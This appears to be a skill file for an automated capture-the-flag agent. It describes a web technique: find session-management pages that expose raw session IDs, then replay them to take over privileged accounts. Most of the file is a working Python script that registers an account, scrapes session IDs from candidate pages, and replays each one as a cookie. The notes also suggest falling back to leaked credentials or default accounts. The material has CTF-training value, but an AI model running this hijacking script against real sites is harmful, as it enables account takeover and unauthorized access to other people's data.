---
id: gap-web-session-management-leak
name: Session management page session-ID disclosure and replay
description: Find authenticated session-management pages that list raw session IDs, then replay a privileged session to take over the account.
category: web
triggers: [session, sessions, session management, old sessions, session id, session cookie, logout, replay, hijack]
tools: [python3, curl]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 86
network: true
validation: tested
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-login-bypass-37376e]
references: [skill:web-category-overview, skill:challenge-login-bypass-37376e]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: tested
---
# Session management page session-ID disclosure and replay

## When to use

- The application has a `/sessions`, `/account/sessions`, or similar authenticated page.
- Sessions are server-side and keyed by an opaque ID in a cookie.
- Session cookies have long or far-future expiry, or "remember me" is always on.
- A normal account can register or log in, but the goal account is privileged.

## Steps

### 1. Register, log in, enumerate session pages, and replay privileged IDs

```python
import http.cookiejar
import random
import re
import string
import urllib.error
import urllib.parse
import urllib.request

BASE = "{target}".rstrip("/")
UA = "Mozilla/5.0 (X11; Linux x86_64) session-audit"
FLAG_RE = re.compile(r"[A-Za-z0-9_]{2,32}\{[^}]{2,160}\}")
SID_RE = re.compile(r"session[:=]\s*([A-Za-z0-9_-]{16,})")

jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


def fetch(path, data=None):
    body = urllib.parse.urlencode(data).encode() if data else None
    req = urllib.request.Request(
        BASE + path,
        data=body,
        headers={"User-Agent": UA, "Accept": "text/html,*/*"},
    )
    try:
        with opener.open(req, timeout=20) as response:
            return response.status, response.geturl(), response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, BASE + path, exc.read().decode("utf-8", "replace")


user = "sess_" + "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(8))
password = "Sess_" + "".join(random.choice(string.ascii_letters + string.digits) for _ in range(12))

# Try common registration field names.
for fields in (
    {"username": user, "password": password, "conf_password": password},
    {"username": user, "password": password, "password2": password},
    {"username": user, "password": password, "confirm_password": password},
    {"username": user, "password": password, "confirm": password},
):
    status, url, text = fetch("/register", fields)
    if status < 400:
        print(f"registered {user!r} via {sorted(fields)} -> {status} {url}")
        break
else:
    print("registration did not succeed; trying login with the generated account")

status, url, text = fetch("/login", {"username": user, "password": password})
print(f"login -> {status} {url}")

pages = ["/sessions", "/session", "/account/sessions", "/admin/sessions", "/sessions/list"]
found = {}
for path in pages:
    status, url, text = fetch(path)
    if status == 404:
        continue
    print(f"GET {path} -> {status} {url} ({len(text)} bytes)")
    for sid in SID_RE.findall(text):
        found[sid] = text
    if found:
        break

if not found:
    print("no session IDs found on the candidate pages")
else:
    print(f"found {len(found)} session ID(s)")
    for sid, page in found.items():
        # Show a masked identifier, then replay it.
        print(f"trying session {sid[:6]}...{sid[-4:]}")
        req = urllib.request.Request(
            BASE + "/",
            headers={"User-Agent": UA, "Cookie": "session=" + sid},
        )
        try:
            with urllib.request.urlopen(req, timeout=20) as response:
                home = response.read().decode("utf-8", "replace")
        except Exception as exc:
            print(f"  replay failed: {type(exc).__name__}: {exc}")
            continue
        flags = sorted(set(FLAG_RE.findall(home)))
        if flags:
            print("FLAG CANDIDATE:", flags[0])
            print(home[:2000])
        elif "admin" in home.lower() or "welcome" in home.lower():
            print("  replay returned an authenticated-looking page")
            print(home[:500])
        else:
            print("  replay returned a non-privileged page")
```

## Expected

The session-management page lists opaque session IDs. Replaying an ID belonging to a privileged user sets the session cookie and returns that user's authenticated homepage, including the flag.

## Notes

- Session IDs are bearer tokens; a page that lists them is equivalent to credential disclosure.
- Far-future cookie expiry is a signal that old sessions remain valid indefinitely.
- If registration is disabled, try leaked credentials, default accounts, or a login from another challenge in the same environment.
- Do not store live session IDs or flags in this skill; the script discovers them at runtime.
- Validated on CyberLab Academy "Old Sessions" (2026-12-01): an authenticated `/sessions` page exposed an admin session ID that replayed to the flag.
